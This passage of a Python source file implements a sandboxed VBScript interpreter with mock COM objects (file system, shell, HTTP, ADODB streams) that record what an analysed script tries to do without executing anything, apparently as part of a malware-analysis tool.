# =============================================================================
# EMULATORS (VBScript / VBE / VBA)  - our own side-effect-free interpreter
# =============================================================================
#
# A VBScript-subset tokenizer, parser and tree-walking interpreter.  Nothing is
# ever executed on the host: CreateObject returns pure-Python mocks that only
# record what the script asked for (command lines, URLs, file writes, registry
# writes).  Unsupported constructs degrade to "skip this statement".

import datetime as _vb_datetime
import inspect as _vb_inspect


class _VbError(Exception):
    """VBScript runtime error (statement is skipped)."""


class _VbParseError(Exception):
    """Unparseable statement (statement is skipped)."""


class _VbFatal(Exception):
    """Step budget / timeout / memory cap: stops the whole run."""


class _VbQuit(Exception):
    """WScript.Quit / End statement."""


class _VbExit(Exception):
    """Exit Do/For/Sub/Function."""

    def __init__(self, kind: str) -> None:
        super().__init__(kind)
        self.kind = kind


class _VbNullType:
    def __repr__(self) -> str:
        return "Null"


class _VbNothingType:
    def __repr__(self) -> str:
        return "Nothing"


VB_NULL = _VbNullType()
VB_NOTHING = _VbNothingType()
_VB_MISSING_NODE = ("missing",)
_VB_MAX_STR = 64 * 1024 * 1024
_VB_MAX_ARRAY = 10_000_000


# --- values --------------------------------------------------------------------

class _VbArray:
    """VB array (0-based, possibly multi-dimensional, nested lists)."""

    def __init__(self, dims: list[int] | None = None, items: list | None = None) -> None:
        if items is not None:
            self.dims = [len(items) - 1]
            self.data: list = list(items)
        else:
            self.dims = list(dims or [-1])
            total = 1
            for d in self.dims:
                total *= max(0, d + 1)
            if total > _VB_MAX_ARRAY:
                raise _VbError("array too large")
            self.data = self._make(self.dims)

    @classmethod
    def _make(cls, dims: list[int]) -> list:
        if not dims:
            return []
        n = max(0, dims[0] + 1)
        if len(dims) == 1:
            return [None] * n
        return [cls._make(dims[1:]) for _ in range(n)]

    def _walk(self, idx: list) -> tuple[list, int]:
        if len(idx) != len(self.dims):
            raise _VbError("Subscript out of range")
        cur = self.data
        for k in idx[:-1]:
            i = _vb_round(_vb_num(k))
            if i < 0 or i >= len(cur):
                raise _VbError("Subscript out of range")
            cur = cur[i]
        i = _vb_round(_vb_num(idx[-1]))
        if i < 0 or i >= len(cur):
            raise _VbError("Subscript out of range")
        return cur, i

    def get(self, idx: list) -> Any:
        cur, i = self._walk(idx)
        return cur[i]

    def set(self, idx: list, value: Any) -> None:
        cur, i = self._walk(idx)
        cur[i] = value

    def ubound(self, dim: int = 1) -> int:
        if dim < 1 or dim > len(self.dims):
            raise _VbError("Subscript out of range")
        return self.dims[dim - 1]

    def redim(self, dims: list[int], preserve: bool) -> None:
        new = _VbArray(dims)
        if preserve:
            def _copy(src: list, dst: list, depth: int) -> None:
                for i in range(min(len(src), len(dst))):
                    if depth + 1 < len(dims) and isinstance(src[i], list):
                        _copy(src[i], dst[i], depth + 1)
                    else:
                        dst[i] = src[i]
            _copy(self.data, new.data, 0)
        self.dims, self.data = new.dims, new.data

    def flat(self) -> list:
        out: list = []

        def _f(x: list) -> None:
            for v in x:
                if isinstance(v, list):
                    _f(v)
                else:
                    out.append(v)
        _f(self.data)
        return out


def _vb_round(x: Any) -> int:
    """Banker's rounding to int (VB CInt/CLng semantics)."""
    if isinstance(x, bool):
        return -1 if x else 0
    if isinstance(x, int):
        return x
    try:
        return int(round(float(x)))
    except (OverflowError, ValueError) as exc:
        raise _VbError("Overflow") from exc


def _vb_fmt_float(f: float) -> str:
    if f != f or f in (float("inf"), float("-inf")):
        raise _VbError("Overflow")
    if f.is_integer() and abs(f) < 1e15:
        return str(int(f))
    s = f"{f:.15g}"
    if "e" in s:
        mant, exp = s.split("e")
        s = f"{mant}E{'+' if not exp.startswith('-') else '-'}{exp.lstrip('+-').lstrip('0') or '0'}"
    return s


def _vb_str(v: Any) -> str:
    """VB string conversion (CStr)."""
    if v is None:
        return ""
    if isinstance(v, str):
        return v
    if isinstance(v, bool):
        return "True" if v else "False"
    if isinstance(v, int):
        return str(v)
    if isinstance(v, float):
        return _vb_fmt_float(v)
    if isinstance(v, (bytes, bytearray)):
        return bytes(v).decode("latin-1")
    if v is VB_NULL:
        return ""
    if isinstance(v, _VbObj):
        return v.vb_str()
    if isinstance(v, _VbArray):
        raise _VbError("Type mismatch (array used as string)")
    if v is VB_NOTHING:
        raise _VbError("Object variable not set")
    return str(v)


_VB_NUM_RE = re.compile(r"^\s*[-+]?(\d+\.?\d*|\.\d+)([eE][-+]?\d+)?\s*$")


def _vb_num(v: Any) -> int | float:
    """VB numeric conversion."""
    if v is None:
        return 0
    if isinstance(v, bool):
        return -1 if v else 0
    if isinstance(v, (int, float)):
        return v
    if isinstance(v, str):
        s = v.strip()
        m = re.match(r"^&[hH]([0-9A-Fa-f]+)&?$", s)
        if m:
            return int(m.group(1), 16)
        if _VB_NUM_RE.match(s):
            f = float(s)
            if re.match(r"^\s*[-+]?\d+\s*$", s):
                return int(s)
            return f
        if s.lower() in ("true", "false"):
            return -1 if s.lower() == "true" else 0
        raise _VbError(f"Type mismatch: '{v[:40]}'")
    if isinstance(v, _VbObj):
        return _vb_num(v.vb_value())
    if v is VB_NULL:
        return 0
    raise _VbError("Type mismatch")


def _vb_int(v: Any) -> int:
    return _vb_round(_vb_num(v))


def _vb_bool(v: Any) -> bool:
    if isinstance(v, bool):
        return v
    if v is None or v is VB_NULL:
        return False
    if isinstance(v, (int, float)):
        return v != 0
    if isinstance(v, str):
        s = v.strip().lower()
        if s in ("true", "false"):
            return s == "true"
        return _vb_num(v) != 0
    if isinstance(v, _VbObj):
        return _vb_bool(v.vb_value())
    raise _VbError("Type mismatch (condition)")


def _vb_compare(a: Any, b: Any, text: bool = False) -> int:
    if isinstance(a, _VbObj):
        a = a.vb_value()
    if isinstance(b, _VbObj):
        b = b.vb_value()
    if isinstance(a, str) and isinstance(b, str):
        x, y = (a.lower(), b.lower()) if text else (a, b)
        return (x > y) - (x < y)
    if a is None and isinstance(b, str):
        a = ""
    if b is None and isinstance(a, str):
        b = ""
    if isinstance(a, str) and isinstance(b, str):
        return (a > b) - (a < b)
    if isinstance(a, str) or isinstance(b, str):
        try:
            x, y = _vb_num(a), _vb_num(b)
        except _VbError:
            sa, sb = _vb_str(a), _vb_str(b)
            return (sa > sb) - (sa < sb)
        return (x > y) - (x < y)
    x, y = _vb_num(a), _vb_num(b)
    return (x > y) - (x < y)


def _vb_to_bytes(d: Any) -> bytes:
    if d is None:
        return b""
    if isinstance(d, (bytes, bytearray)):
        return bytes(d)
    if isinstance(d, _VbArray):
        return bytes(_vb_int(x) & 0xFF for x in d.flat())
    if isinstance(d, str):
        try:
            return d.encode("latin-1")
        except UnicodeEncodeError:
            return d.encode("utf-16-le")
    return _vb_str(d).encode("latin-1", "replace")


def _vb_charset_codec(cs: str) -> str:
    c = (cs or "unicode").strip().lower()
    if c in ("unicode", "utf-16", "utf-16le", "unicodefffe"):
        return "utf-16-le"
    if c in ("us-ascii", "ascii", "windows-1252", "iso-8859-1", "latin1", "x-ansi", "_autodetect"):
        return "latin-1"
    try:
        codecs_name = c.replace("_", "-")
        "".encode(codecs_name)
        return codecs_name
    except LookupError:
        return "latin-1"


# --- mock COM objects ----------------------------------------------------------

class _VbObj:
    """Base mock object: ``m_<name>`` methods, ``props`` dict, case-insensitive."""

    progid = "Object"
    default: str | None = None

    def __init__(self, emu: "_VbInterp") -> None:
        self.emu = emu
        self.props: dict[str, Any] = {}

    def vb_call(self, name: str, args: list) -> Any:
        name = name.lower()
        if name in self.props:
            v = self.props[name]
            return self.emu.apply_value(v, args) if args else v
        m = getattr(self, "m_" + name, None)
        if m is not None:
            return m(*args)
        return self.vb_missing(name, args)

    def vb_missing(self, name: str, args: list) -> Any:
        self.emu.log_obj(f"{self.progid}.{name}({', '.join(_vb_safe_repr(a) for a in args)})")
        return _VbGeneric(self.emu, f"{self.progid}.{name}")

    def vb_let(self, name: str, value: Any, args: list | None = None) -> None:
        name = name.lower()
        s = getattr(self, "s_" + name, None)
        if s is not None:
            s(value, *(args or []))
            return
        self.props[name] = value
        self.on_set(name, value)

    def on_set(self, name: str, value: Any) -> None:
        """Hook for property writes (subclasses record interesting ones)."""

    def vb_default(self, args: list) -> Any:
        if self.default:
            return self.vb_call(self.default, args)
        raise _VbError(f"{self.progid} has no default member")

    def vb_set_default(self, args: list, value: Any) -> None:
        if self.default:
            self.vb_let(self.default, value, args)
            return
        raise _VbError(f"{self.progid} has no default member")

    def vb_value(self) -> Any:
        if self.default:
            return self.vb_call(self.default, [])
        return ""

    def vb_str(self) -> str:
        return _vb_str(self.vb_value())

    def vb_iter(self) -> list:
        return []


def _vb_safe_repr(v: Any) -> str:
    try:
        if isinstance(v, _VbObj):
            return f"<{v.progid}>"
        if isinstance(v, _VbArray):
            return f"<array {len(v.flat())}>"
        if isinstance(v, (bytes, bytearray)):
            return f"<{len(v)} bytes>"
        return _vb_str(v)[:200]
    except Exception:  # noqa: BLE001
        return "?"


class _VbGeneric(_VbObj):
    """Unknown object: records every member access/call, converts to ''."""

    def __init__(self, emu: "_VbInterp", name: str) -> None:
        super().__init__(emu)
        self.progid = name[:200]

    def vb_call(self, name: str, args: list) -> Any:
        if name.lower() in self.props:
            return super().vb_call(name, args)
        return self.vb_missing(name.lower(), args)

    def vb_default(self, args: list) -> Any:
        self.emu.log_obj(f"{self.progid}({', '.join(_vb_safe_repr(a) for a in args)})")
        return _VbGeneric(self.emu, self.progid + "()")

    def vb_set_default(self, args: list, value: Any) -> None:
        self.emu.log_obj(f"{self.progid}(...) = {_vb_safe_repr(value)}")

    def on_set(self, name: str, value: Any) -> None:
        self.emu.log_obj(f"{self.progid}.{name} = {_vb_safe_repr(value)}")

    def vb_value(self) -> Any:
        return ""


class _VbCollection(_VbObj):
    progid = "Collection"
    default = "item"

    def __init__(self, emu: "_VbInterp", items: list | None = None) -> None:
        super().__init__(emu)
        self.items: list = list(items or [])
        self.keys: dict[str, int] = {}

    def m_add(self, item: Any = None, key: Any = None, *rest: Any) -> None:
        if key is not None:
            self.keys[_vb_str(key).lower()] = len(self.items)
        self.items.append(item)

    def m_item(self, idx: Any = None) -> Any:
        if isinstance(idx, str):
            i = self.keys.get(idx.lower())
            if i is None:
                raise _VbError("Invalid procedure call")
            return self.items[i]
        i = _vb_int(idx) - 1
        if i < 0 or i >= len(self.items):
            raise _VbError("Subscript out of range")
        return self.items[i]

    def m_count(self) -> int:
        return len(self.items)

    def m_remove(self, idx: Any = None) -> None:
        i = self.keys.pop(idx.lower(), None) if isinstance(idx, str) else _vb_int(idx) - 1
        if i is not None and 0 <= i < len(self.items):
            self.items.pop(i)

    def vb_iter(self) -> list:
        return list(self.items)


class _VbDict(_VbObj):
    progid = "Scripting.Dictionary"
    default = "item"

    def __init__(self, emu: "_VbInterp") -> None:
        super().__init__(emu)
        self.data: dict[Any, tuple[Any, Any]] = {}

    @staticmethod
    def _k(k: Any) -> Any:
        if isinstance(k, (int, float)) and not isinstance(k, bool):
            return ("n", float(k))
        if isinstance(k, _VbObj):
            return ("o", id(k))
        return ("s", _vb_str(k))

    def m_add(self, k: Any = None, v: Any = None) -> None:
        kk = self._k(k)
        if kk in self.data:
            raise _VbError("This key is already associated with an element of this collection")
        self.data[kk] = (k, v)

    def m_item(self, k: Any = None) -> Any:
        kk = self._k(k)
        if kk not in self.data:
            self.data[kk] = (k, None)
        return self.data[kk][1]

    def s_item(self, value: Any, k: Any = None) -> None:
        self.data[self._k(k)] = (k, value)

    def m_exists(self, k: Any = None) -> bool:
        return self._k(k) in self.data

    def m_keys(self) -> _VbArray:
        return _VbArray(items=[k for k, _ in self.data.values()])

    def m_items(self) -> _VbArray:
        return _VbArray(items=[v for _, v in self.data.values()])

    def m_count(self) -> int:
        return len(self.data)

    def m_remove(self, k: Any = None) -> None:
        self.data.pop(self._k(k), None)

    def m_removeall(self) -> None:
        self.data.clear()

    def vb_iter(self) -> list:
        return [k for k, _ in self.data.values()]


class _VbMatch(_VbObj):
    progid = "Match"
    default = "value"

    def __init__(self, emu: "_VbInterp", m: re.Match) -> None:
        super().__init__(emu)
        self.m = m

    def m_value(self) -> str:
        return self.m.group(0)

    def m_firstindex(self) -> int:
        return self.m.start()

    def m_length(self) -> int:
        return len(self.m.group(0))

    def m_submatches(self, i: Any = None) -> Any:
        subs = _VbCollection(self.emu, [g if g is not None else None for g in self.m.groups()])
        subs.default = "_sub"
        subs.m__sub = lambda idx=None: subs.items[_vb_int(idx)]  # type: ignore[attr-defined]
        return subs if i is None else subs.items[_vb_int(i)]


class _VbRegExp(_VbObj):
    progid = "VBScript.RegExp"

    def __init__(self, emu: "_VbInterp") -> None:
        super().__init__(emu)
        self.props.update({"pattern": "", "global": False, "ignorecase": False, "multiline": False})

    def _re(self) -> re.Pattern:
        flags = 0
        if _vb_bool(self.props.get("ignorecase")):
            flags |= re.I
        if _vb_bool(self.props.get("multiline")):
            flags |= re.M
        try:
            return re.compile(_vb_str(self.props.get("pattern")), flags)
        except re.error as exc:
            raise _VbError(f"bad regex: {exc}") from exc

    def m_test(self, s: Any = None) -> bool:
        return self._re().search(_vb_str(s)[: LIMITS["max_regex_input"]]) is not None

    def m_replace(self, s: Any = None, r: Any = None) -> str:
        repl = re.sub(r"\$(\d)", r"\\\1", _vb_str(r).replace("\\", "\\\\")).replace("$&", r"\g<0>")
        return self._re().sub(repl, _vb_str(s)[: LIMITS["max_regex_input"]],
                              count=0 if _vb_bool(self.props.get("global")) else 1)

    def m_execute(self, s: Any = None) -> _VbCollection:
        text = _vb_str(s)[: LIMITS["max_regex_input"]]
        it = self._re().finditer(text)
        ms = [_VbMatch(self.emu, m) for m in (it if _vb_bool(self.props.get("global")) else list(it)[:1])]
        col = _VbCollection(self.emu, ms)
        col.progid = "MatchCollection"
        col.m_item = lambda i=None: ms[_vb_int(i)]  # type: ignore[method-assign]
        return col


class _VbTextStream(_VbObj):
    progid = "TextStream"

    def __init__(self, emu: "_VbInterp", path: str, mode: str, content: str = "",
                 unicode: bool = False) -> None:
        super().__init__(emu)
        self.path, self.mode, self.content, self.pos, self.unicode = path, mode, content, 0, unicode
        if mode == "w":
            emu.fs_write(path, b"", False)

    def _w(self, s: str) -> None:
        if self.mode == "r":
            raise _VbError("Bad file mode")
        self.emu.fs_write(self.path, s.encode("utf-16-le" if self.unicode else "utf-8", "replace"), True)

    def m_write(self, s: Any = None) -> None:
        self._w(_vb_str(s))

    def m_writeline(self, s: Any = None) -> None:
        self._w(_vb_str(s) + "\r\n")

    def m_writeblanklines(self, n: Any = None) -> None:
        self._w("\r\n" * min(10000, max(0, _vb_int(n))))

    def m_readall(self) -> str:
        r = self.content[self.pos:]
        self.pos = len(self.content)
        return r

    def m_readline(self) -> str:
        i = self.content.find("\n", self.pos)
        if i < 0:
            r, self.pos = self.content[self.pos:], len(self.content)
        else:
            r, self.pos = self.content[self.pos:i].rstrip("\r"), i + 1
        return r

    def m_read(self, n: Any = None) -> str:
        k = max(0, _vb_int(n))
        r = self.content[self.pos:self.pos + k]
        self.pos += len(r)
        return r

    def m_skipline(self) -> None:
        self.m_readline()

    def m_skip(self, n: Any = None) -> None:
        self.pos += max(0, _vb_int(n))

    def m_atendofstream(self) -> bool:
        return self.pos >= len(self.content)

    def m_atendofline(self) -> bool:
        return self.pos >= len(self.content) or self.content[self.pos] in "\r\n"

    def m_close(self) -> None:
        self.emu.log_obj(f"TextStream.Close {self.path}")

    def m_line(self) -> int:
        return self.content[: self.pos].count("\n") + 1


class _VbFolder(_VbObj):
    progid = "Folder"
    default = "path"

    def __init__(self, emu: "_VbInterp", path: str) -> None:
        super().__init__(emu)
        self.path = path

    def m_path(self) -> str:
        return self.path

    def m_name(self) -> str:
        return re.split(r"[\\/]", self.path)[-1]

    def m_files(self) -> _VbCollection:
        return _VbCollection(self.emu)

    def m_subfolders(self) -> _VbCollection:
        return _VbCollection(self.emu)

    def m_createtextfile(self, name: Any = None, *a: Any) -> _VbTextStream:
        return _VbTextStream(self.emu, self.path.rstrip("\\") + "\\" + _vb_str(name), "w")

    def m_delete(self, *a: Any) -> None:
        self.emu.log_obj(f"Folder.Delete {self.path}")


class _VbFile(_VbObj):
    progid = "File"
    default = "path"

    def __init__(self, emu: "_VbInterp", path: str) -> None:
        super().__init__(emu)
        self.path = path

    def m_path(self) -> str:
        return self.path

    def m_name(self) -> str:
        return re.split(r"[\\/]", self.path)[-1]

    def m_size(self) -> int:
        return len(self.emu.fs_read(self.path) or b"")

    def m_parentfolder(self) -> _VbFolder:
        return _VbFolder(self.emu, self.path.rsplit("\\", 1)[0])

    def m_openastextstream(self, mode: Any = None, fmt: Any = None) -> _VbTextStream:
        m = _vb_int(mode) if mode is not None else 1
        if m in (2, 8):
            return _VbTextStream(self.emu, self.path, "w" if m == 2 else "a")
        return _VbTextStream(self.emu, self.path, "r", decode_text(self.emu.fs_read(self.path) or b""))

    def m_delete(self, *a: Any) -> None:
        self.emu.log_obj(f"File.Delete {self.path}")

    def m_copy(self, dst: Any = None, *a: Any) -> None:
        data = self.emu.fs_read(self.path)
        if data is not None:
            self.emu.fs_write(_vb_str(dst), data, False)
        self.emu.log_obj(f"File.Copy {self.path} -> {_vb_str(dst)}")


class _VbFso(_VbObj):
    progid = "Scripting.FileSystemObject"

    def m_createtextfile(self, path: Any = None, overwrite: Any = None, unicode: Any = None) -> _VbTextStream:
        p = _vb_str(path)
        self.emu.log_obj(f"FileSystemObject.CreateTextFile {p}")
        return _VbTextStream(self.emu, p, "w", unicode=bool(unicode is not None and _vb_bool(unicode)))

    def m_opentextfile(self, path: Any = None, mode: Any = None, create: Any = None, fmt: Any = None) -> _VbTextStream:
        p = _vb_str(path)
        m = _vb_int(mode) if mode is not None else 1
        self.emu.log_obj(f"FileSystemObject.OpenTextFile {p} mode={m}")
        uni = fmt is not None and _vb_int(fmt) == -1
        if m in (2, 8):
            return _VbTextStream(self.emu, p, "w" if m == 2 else "a", unicode=uni)
        return _VbTextStream(self.emu, p, "r", decode_text(self.emu.fs_read(p) or b""))

    def m_getspecialfolder(self, n: Any = None) -> _VbFolder:
        i = _vb_int(n)
        return _VbFolder(self.emu, {0: "C:\\Windows", 1: "C:\\Windows\\System32"}.get(i, self.emu.env_get("TEMP")))

    def m_fileexists(self, p: Any = None) -> bool:
        return self.emu.fs_read(_vb_str(p)) is not None

    def m_folderexists(self, p: Any = None) -> bool:
        return True

    def m_driveexists(self, p: Any = None) -> bool:
        return True

    def m_getfile(self, p: Any = None) -> _VbFile:
        return _VbFile(self.emu, _vb_str(p))

    def m_getfolder(self, p: Any = None) -> _VbFolder:
        return _VbFolder(self.emu, _vb_str(p))

    def m_createfolder(self, p: Any = None) -> _VbFolder:
        self.emu.log_obj(f"FileSystemObject.CreateFolder {_vb_str(p)}")
        return _VbFolder(self.emu, _vb_str(p))

    def m_gettempname(self) -> str:
        self.emu.temp_counter += 1
        return f"rad{self.emu.temp_counter:05X}.tmp"

    def m_buildpath(self, a: Any = None, b: Any = None) -> str:
        sa = _vb_str(a)
        return sa + ("" if sa.endswith(("\\", "/")) else "\\") + _vb_str(b)

    def m_getfilename(self, p: Any = None) -> str:
        return re.split(r"[\\/]", _vb_str(p))[-1]

    def m_getbasename(self, p: Any = None) -> str:
        return re.sub(r"\.[^.]*$", "", self.m_getfilename(p))

    def m_getextensionname(self, p: Any = None) -> str:
        m = re.search(r"\.([^.\\/]*)$", _vb_str(p))
        return m.group(1) if m else ""

    def m_getparentfoldername(self, p: Any = None) -> str:
        s = _vb_str(p)
        i = max(s.rfind("\\"), s.rfind("/"))
        return s[:i] if i >= 0 else ""

    def m_getabsolutepathname(self, p: Any = None) -> str:
        return _vb_str(p)

    def m_getdrivename(self, p: Any = None) -> str:
        return _vb_str(p)[:2]

    def _copy(self, what: str, s: Any, d: Any) -> None:
        data = self.emu.fs_read(_vb_str(s))
        if data is not None:
            self.emu.fs_write(_vb_str(d), data, False)
        self.emu.log_obj(f"FileSystemObject.{what} {_vb_str(s)} -> {_vb_str(d)}")

    def m_copyfile(self, s: Any = None, d: Any = None, *a: Any) -> None:
        self._copy("CopyFile", s, d)

    def m_movefile(self, s: Any = None, d: Any = None) -> None:
        self._copy("MoveFile", s, d)
        src, dst = _vb_str(s).replace("/", "\\").lower(), _vb_str(d).replace("/", "\\").lower()
        if src != dst and dst in self.emu.files:
            self.emu.files.pop(src, None)

    def m_deletefile(self, p: Any = None, *a: Any) -> None:
        self.emu.log_obj(f"FileSystemObject.DeleteFile {_vb_str(p)}")

    def m_deletefolder(self, p: Any = None, *a: Any) -> None:
        self.emu.log_obj(f"FileSystemObject.DeleteFolder {_vb_str(p)}")

    def m_drives(self) -> _VbCollection:
        return _VbCollection(self.emu)


class _VbStream(_VbObj):
    progid = "ADODB.Stream"

    def __init__(self, emu: "_VbInterp") -> None:
        super().__init__(emu)
        self.buf = bytearray()
        self.props.update({"type": 2, "charset": "Unicode", "position": 0, "mode": 3, "state": 0})

    def _pos(self) -> int:
        return max(0, min(len(self.buf), _vb_int(self.props.get("position"))))

    def _put(self, b: bytes) -> None:
        p = self._pos()
        self.buf = self.buf[:p] + bytearray(b)
        if len(self.buf) > LIMITS["max_layer_bytes"]:
            raise _VbFatal("stream too large")
        self.props["position"] = len(self.buf)

    def _take(self, n: Any) -> bytes:
        p = self._pos()
        k = len(self.buf) - p if n is None or _vb_int(n) < 0 else _vb_int(n)
        r = bytes(self.buf[p:p + k])
        self.props["position"] = p + len(r)
        return r

    def m_open(self, *a: Any) -> None:
        self.props["state"] = 1

    def m_write(self, d: Any = None) -> None:
        self._put(_vb_to_bytes(d))

    def m_writetext(self, s: Any = None, opt: Any = None) -> None:
        text = _vb_str(s) + ("\r\n" if opt is not None and _vb_int(opt) == 1 else "")
        self._put(text.encode(_vb_charset_codec(_vb_str(self.props.get("charset"))), "replace"))

    def m_readtext(self, n: Any = None) -> str:
        codec = _vb_charset_codec(_vb_str(self.props.get("charset")))
        raw = self._take(None if n is None or _vb_int(n) < 0 else _vb_int(n) * (2 if codec == "utf-16-le" else 1))
        if codec == "utf-16-le" and raw[:2] == b"\xff\xfe":
            raw = raw[2:]
        return raw.decode(codec, "replace")

    def m_read(self, n: Any = None) -> bytes:
        return self._take(n)

    def m_savetofile(self, path: Any = None, opt: Any = None) -> None:
        p = _vb_str(path)
        self.emu.log_obj(f"ADODB.Stream.SaveToFile {p}")
        self.emu.fs_write(p, bytes(self.buf), False)

    def m_loadfromfile(self, path: Any = None) -> None:
        self.emu.log_obj(f"ADODB.Stream.LoadFromFile {_vb_str(path)}")
        self.buf = bytearray(self.emu.fs_read(_vb_str(path)) or b"")
        self.props["position"] = 0

    def m_size(self) -> int:
        return len(self.buf)

    def m_eos(self) -> bool:
        return self._pos() >= len(self.buf)

    def m_seteos(self) -> None:
        self.buf = self.buf[: self._pos()]

    def m_copyto(self, dst: Any = None, n: Any = None) -> None:
        data = self._take(n)
        if isinstance(dst, _VbStream):
            dst._put(data)

    def m_close(self) -> None:
        self.props["state"] = 0

    def m_flush(self) -> None:
        return None

    def m_skipline(self) -> None:
        return None


class _VbHttp(_VbObj):
    def __init__(self, emu: "_VbInterp", progid: str) -> None:
        super().__init__(emu)
        self.progid = progid
        self.props.update({"readystate": 0, "status": 0, "statustext": "", "responsetext": "",
                           "responsebody": b""})

    def m_open(self, method: Any = None, url: Any = None, *a: Any) -> None:
        u = _vb_str(url)
        self.emu.add_url(u)
        self.emu.log_obj(f"{self.progid}.Open {_vb_str(method)} {u}")
        self.props["readystate"] = 1

    def m_send(self, body: Any = None) -> None:
        if body is not None and _vb_safe_repr(body):
            self.emu.log_obj(f"{self.progid}.Send body: {_vb_safe_repr(body)}")
        self.props.update({"readystate": 4, "status": 200, "statustext": "OK",
                           "responsetext": EMU_FAKE_RESPONSE, "responsebody": EMU_FAKE_RESPONSE.encode(),
                           "responsestream": EMU_FAKE_RESPONSE.encode()})

    def m_setrequestheader(self, h: Any = None, v: Any = None) -> None:
        self.emu.log_obj(f"{self.progid}.setRequestHeader {_vb_str(h)}: {_vb_safe_repr(v)}")

    def m_getresponseheader(self, *a: Any) -> str:
        return ""

    def m_getallresponseheaders(self) -> str:
        return ""

    def m_waitforresponse(self, *a: Any) -> bool:
        return True

    def m_settimeouts(self, *a: Any) -> None:
        return None

    def m_setoption(self, *a: Any) -> None:
        return None

    def m_setproxy(self, *a: Any) -> None:
        return None

    def m_abort(self) -> None:
        return None


class _VbExecObj(_VbObj):
    progid = "WshScriptExec"

    def __init__(self, emu: "_VbInterp") -> None:
        super().__init__(emu)
        self.props.update({"status": 1, "exitcode": 0, "processid": 4242,
                           "stdout": _VbTextStream(emu, "StdOut", "r", ""),
                           "stderr": _VbTextStream(emu, "StdErr", "r", ""),
                           "stdin": _VbGeneric(emu, "StdIn")})

    def m_terminate(self) -> None:
        return None


class _VbItemMap(_VbObj):
    """Callable map (SpecialFolders, Environment)."""

    default = "item"

    def __init__(self, emu: "_VbInterp", progid: str, data: dict[str, str], upper: bool) -> None:
        super().__init__(emu)
        self.progid, self.data, self.upper = progid, data, upper

    def m_item(self, k: Any = None) -> str:
        key = _vb_str(k)
        return self.data.get(key.upper() if self.upper else key.lower(), "")

    def m_count(self) -> int:
        return len(self.data)

    def m_remove(self, *a: Any) -> None:
        return None

    def s_item(self, value: Any, k: Any = None) -> None:
        self.emu.log_obj(f"{self.progid}({_vb_str(k)}) = {_vb_safe_repr(value)}")


class _VbShortcut(_VbObj):
    progid = "WshShortcut"

    def __init__(self, emu: "_VbInterp", path: str) -> None:
        super().__init__(emu)
        self.path = path
        self.props.update({"targetpath": "", "arguments": "", "workingdirectory": "", "windowstyle": 1,
                           "iconlocation": "", "description": "", "hotkey": "", "fullname": path})

    def m_save(self) -> None:
        tgt = f"{_vb_str(self.props.get('targetpath'))} {_vb_str(self.props.get('arguments'))}".strip()
        self.emu.log_obj(f"Shortcut.Save {self.path} -> {tgt}")
        self.emu.fs_write(self.path, f"[shortcut] {tgt}".encode("utf-8", "replace"), False)


class _VbShell(_VbObj):
    progid = "WScript.Shell"

    def __init__(self, emu: "_VbInterp") -> None:
        super().__init__(emu)
        self.reg: dict[str, Any] = {}
        self.props["currentdirectory"] = EMU_SCRIPT_DIR

    def m_run(self, cmd: Any = None, style: Any = None, wait: Any = None) -> int:
        self.emu.log_obj("WScript.Shell.Run")
        self.emu.add_run(_vb_str(cmd))
        return 0

    def m_exec(self, cmd: Any = None) -> _VbExecObj:
        self.emu.log_obj("WScript.Shell.Exec")
        self.emu.add_run(_vb_str(cmd))
        return _VbExecObj(self.emu)

    def m_expandenvironmentstrings(self, s: Any = None) -> str:
        return re.sub(r"%([^%\s]+)%", lambda m: self.emu.env_get(m.group(1)) or m.group(0), _vb_str(s))

    def m_regwrite(self, k: Any = None, v: Any = None, t: Any = None) -> None:
        self.reg[_vb_str(k).lower()] = v
        self.emu.log_obj(f"RegWrite {_vb_str(k)} = {_vb_safe_repr(v)}")

    def m_regread(self, k: Any = None) -> Any:
        self.emu.log_obj(f"RegRead {_vb_str(k)}")
        return self.reg.get(_vb_str(k).lower(), "")

    def m_regdelete(self, k: Any = None) -> None:
        self.emu.log_obj(f"RegDelete {_vb_str(k)}")

    def m_specialfolders(self, name: Any = None) -> Any:
        sf = _VbItemMap(self.emu, "SpecialFolders", EMU_SPECIAL_FOLDERS, upper=False)
        return sf if name is None else sf.m_item(name)

    def m_environment(self, kind: Any = None) -> _VbItemMap:
        self.emu.env_reads.add("env:*")
        return _VbItemMap(self.emu, "WshEnvironment", self.emu.env, upper=True)

    def m_createshortcut(self, path: Any = None) -> _VbShortcut:
        self.emu.log_obj(f"WScript.Shell.CreateShortcut {_vb_str(path)}")
        return _VbShortcut(self.emu, _vb_str(path))

    def m_popup(self, msg: Any = None, *a: Any) -> int:
        self.emu.output.append(_vb_str(msg))
        return 1

    def m_sendkeys(self, k: Any = None, *a: Any) -> None:
        self.emu.log_obj(f"SendKeys {_vb_str(k)}")

    def m_appactivate(self, *a: Any) -> bool:
        return True

    def m_logevent(self, t: Any = None, m: Any = None, *a: Any) -> bool:
        self.emu.log_obj(f"LogEvent {_vb_str(m)}")
        return True


class _VbShellApp(_VbObj):
    progid = "Shell.Application"

    def m_shellexecute(self, f: Any = None, args: Any = None, d: Any = None, verb: Any = None, show: Any = None) -> int:
        self.emu.log_obj("Shell.Application.ShellExecute")
        self.emu.add_run(f"{_vb_str(f)} {_vb_str(args)}".strip())
        return 0

    def m_open(self, p: Any = None) -> None:
        self.emu.add_run(_vb_str(p))

    def m_namespace(self, p: Any = None) -> "_VbShellFolder":
        return _VbShellFolder(self.emu, _vb_str(p))

    def m_windows(self) -> _VbCollection:
        return _VbCollection(self.emu)


_VB_UNZIP_MAX_FILES = 64
#: a member that is larger than a layer may be (padded/inflated payload) is
#: captured truncated anyway; keep only its head so downstream hashing/scans stay fast
_VB_UNZIP_OVERSIZE_KEEP = 16 * 1024 * 1024


class _VbShellItems(_VbCollection):
    """``Folder.Items()``: for a zip "folder" the archive members (unzip via CopyHere)."""

    progid = "FolderItems"

    def __init__(self, emu: "_VbInterp", folder: "_VbShellFolder") -> None:
        super().__init__(emu, [])
        self.folder = folder
        self.items = [_VbGeneric(emu, f"FolderItem {n}") for n, _d in folder.members()]


class _VbShellFolder(_VbObj):
    """``Shell.Application.Namespace(path)``; zip files behave like folders (built-in unzip)."""

    progid = "Shell.Folder"

    def __init__(self, emu: "_VbInterp", path: str) -> None:
        super().__init__(emu)
        self.path = path
        self.props.update({"title": path.rstrip("\\").rsplit("\\", 1)[-1]})

    def members(self) -> list[tuple[str, bytes]]:
        """(name, data) of the zip archive at this path, bounded; [] when not a zip."""
        data = self.emu.fs_read(self.path)
        if not data or not data.startswith(b"PK"):
            return []
        cache: dict = self.emu.__dict__.setdefault("unzip_cache", {})
